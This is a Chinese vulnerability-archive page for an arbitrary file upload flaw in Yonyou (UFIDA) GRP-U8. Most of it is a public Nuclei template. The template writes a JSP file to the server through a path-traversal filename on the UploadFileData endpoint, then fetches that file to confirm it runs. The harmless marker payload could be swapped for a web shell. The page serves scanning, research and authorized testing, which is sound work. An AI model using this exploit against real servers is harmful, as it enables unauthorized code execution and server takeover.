---
title: 'grp-u8-uploadfiledata: UFIDA GRP-U8 UploadFileData - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友GRP-U8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/grp-u8-uploadfiledata-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/jie_7un7YxvSDo_acA0tfcFO_Lx8XJwpSLyKPqyfTVybndB5GQz5XoSlEWUQv9nRdzbxGXYK1xtRnsxOR0_7aJYrk35oKWyg6UQ0kEWGE8ALcAGCmw
references:
- https://www.cnblogs.com/pursue-security/p/17685037.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-GRP-U8-UploadFileData-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-u8-UploadFileData-fileupload.yaml
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/admin772/POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-UploadFileData%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.ddpoc.com/DVB-2022-3842.html
- https://avd.aliyun.com/detail?id=AVD-2022-1395689
- https://github.com/Y-my-HH/GRP-U8-UploadFile/activity
- https://s4e.io/tools/ufida-grp-u8-arbitrary-file-upload
---

# grp-u8-uploadfiledata: UFIDA GRP-U8 UploadFileData - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jie_7un7YxvSDo_acA0tfcFO_Lx8XJwpSLyKPqyfTVybndB5GQz5XoSlEWUQv9nRdzbxGXYK1xtRnsxOR0_7aJYrk35oKWyg6UQ0kEWGE8ALcAGCmw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友GRP-U8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

File upload vulnerability in UFIDA U8+ERP customer relationship management software. An attacker can use this vulnerability to gain control of the server.

## PoC

```yaml
id: grp-u8-uploadfiledata

info:
  name: UFIDA GRP-U8 UploadFileData - Arbitrary File Upload
  author: SleepingBag945
  severity: critical
  description: |
    File upload vulnerability in UFIDA U8+ERP customer relationship management software. An attacker can use this vulnerability to gain control of the server.
  reference:
    - https://mp.weixin.qq.com/s/DZXFxLC7fFKbPUWrdyITag
  metadata:
    verified: true
    max-request: 2
    fofa-query: title="用友GRP-U8行政事业内控管理软件"
  tags: yonyou,fileupload,grp,intrusive,vuln

http:
  - raw:
      - |
        POST /UploadFileData?action=upload_file&filename=../{{randstr_1}}.jsp HTTP/1.1
        Host: {{Hostname}}
        Content-Length: 327
        Accept: */*
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryqoqnjtcw
        Accept-Encoding: gzip

        ------WebKitFormBoundaryqoqnjtcw
        Content-Disposition: form-data; name="upload"; filename="emgeyr.jsp"
        Content-Type: application/octet-stream

        <% {out.print("{{randstr_2}}");} %>
        ------WebKitFormBoundaryqoqnjtcw
        Content-Disposition: form-data; name="submit"

        submit
        ------WebKitFormBoundaryqoqnjtcw--
      - |
        GET /R9iPortal/{{randstr_1}}.jsp HTTP/1.1
        Host: {{Hostname}}
        Accept-Encoding: gzip

    matchers:
      - type: dsl
        dsl:
          - "status_code_1 == 200 && contains(body_1,'showSucceedMsg')"
          - "status_code_2 == 200 && contains(body_2,'{{randstr_2}}')"
        condition: and
# digest: 4a0a00473045022100df4941a4345f819cf58ac7200d498635c7023c178c37c822531288e23c7b803e02202a80370b447413f3dfa812172cf5d9b8f8afd11e8805115d7c38203cab0bf1f9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_grp-u8-uploadfiledata-ufida-grp-u8-uploadfiledata-arbitrary-file-upload.yaml`](../../pocs/2025/2025_grp-u8-uploadfiledata-ufida-grp-u8-uploadfiledata-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/grp-u8-uploadfiledata-fileupload.yaml
- https://www.cnblogs.com/pursue-security/p/17685037.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-GRP-U8-UploadFileData-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-u8-UploadFileData-fileupload.yaml
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/admin772/POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-UploadFileData%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.ddpoc.com/DVB-2022-3842.html
- https://avd.aliyun.com/detail?id=AVD-2022-1395689
- https://github.com/Y-my-HH/GRP-U8-UploadFile/activity
- https://s4e.io/tools/ufida-grp-u8-arbitrary-file-upload
